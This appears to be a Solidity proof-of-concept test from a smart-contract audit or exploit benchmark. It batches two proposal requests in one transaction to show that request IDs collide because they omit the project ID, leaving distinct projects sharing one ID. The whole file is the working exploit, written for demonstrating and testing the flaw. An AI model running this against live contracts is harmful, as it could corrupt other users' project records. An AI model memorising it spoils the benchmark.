// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

interface IBlueprintProposal_185_L13_r2 {
    function createProjectIDAndProposalRequest(
        bytes32 projectId,
        string calldata base64RecParam,
        string calldata serverURL
    ) external returns (bytes32 requestID);
}

contract Batcher_185_L13_r2 {
    function batchProposals(
        address target,
        bytes32 pidA,
        bytes32 pidB,
        string calldata base64RecParam,
        string calldata serverURL
    ) external returns (bytes32 idA, bytes32 idB) {
        idA = IBlueprintProposal_185_L13_r2(target).createProjectIDAndProposalRequest(pidA, base64RecParam, serverURL);
        idB = IBlueprintProposal_185_L13_r2(target).createProjectIDAndProposalRequest(pidB, base64RecParam, serverURL);
    }
}

contract Exploit_185_L13_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        Batcher_185_L13_r2 batcher = new Batcher_185_L13_r2();
        bytes32 pidA = keccak256("same-block-project-A");
        bytes32 pidB = keccak256("same-block-project-B");
        string memory recParam = "eyJ0eXBlIjoiREEiLCJsYXRlbmN5Ijo1fQ==";
        string memory serverURL = "https://app.crestal.network";

        (bytes32 idA, bytes32 idB) =
            batcher.batchProposals(address(blueprint), pidA, pidB, recParam, serverURL);

        // Both calls succeed in one tx (same block.timestamp, same msg.sender, same recParam),
        // and the requestID omits projectId -> guaranteed collision.
        assertEq(idA, idB, "proposal requestIDs did not collide");
        assertEq(
            blueprint.getLatestProposalRequestID(address(batcher)),
            idA,
            "latest proposal request id not overwritten"
        );

        // Both distinct projects now share the identical requestProposalID.
        (, bytes32 storedA,) = blueprint.getProjectInfo(pidA);
        (, bytes32 storedB,) = blueprint.getProjectInfo(pidB);
        assertEq(storedA, storedB, "projects do not share colliding requestProposalID");
        assertEq(storedA, idA, "stored requestProposalID mismatch");
    }
}

